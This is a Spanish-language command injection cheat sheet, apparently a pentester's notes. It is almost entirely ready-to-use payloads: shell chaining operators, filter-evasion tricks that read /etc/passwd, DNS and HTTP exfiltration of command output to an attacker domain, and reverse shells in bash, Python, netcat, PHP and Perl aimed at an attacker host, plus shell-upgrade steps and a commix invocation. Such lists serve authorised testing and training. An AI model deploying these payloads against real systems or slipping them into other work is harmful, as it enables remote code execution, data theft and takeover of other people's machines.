# 💥 Command Injection

**Tags:** cmdi, injection, rce, os-command, web

---

## Operadores de Concatenación

```bash
; id
| id
|| id
&& id
& id
`id`
$(id)
$(command)
```

## Bypass de Filtros

```bash
# Espacios
{id}
$IFS
${IFS}
id%0aid       (newline)
id%09id       (tab)

# Comillas y caracteres especiales
c"a"t /etc/passwd
c'a't /etc/passwd
/???/??t /etc/passwd        (glob: /bin/cat)
/???/p?ng -c1 127.0.0.1

# Variables de entorno
$PATH → /usr/local/sbin:/usr/local/bin...
${PATH:0:1}  → /
```

## Out-of-Band / Exfiltración DNS

```bash
nslookup $(whoami).ATTACKER.com
curl http://$(id|base64).ATTACKER.com
ping -c1 $(whoami).ATTACKER.com
```

## Reverse Shells

```bash
# Bash
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'

# Python
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'

# Netcat
nc -e /bin/bash ATTACKER 4444
nc ATTACKER 4444 | /bin/bash | nc ATTACKER 4445

# PHP
php -r '$s=fsockopen("ATTACKER",4444);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'
```

## Upgrade de Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
CTRL+Z
stty raw -echo; fg
export TERM=xterm
stty rows 50 cols 200
```

## Herramientas

- `commix --url="http://TARGET/vuln.php?cmd=INJECT_HERE"` — Automático

## Referencias

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
- https://portswigger.net/web-security/os-command-injection
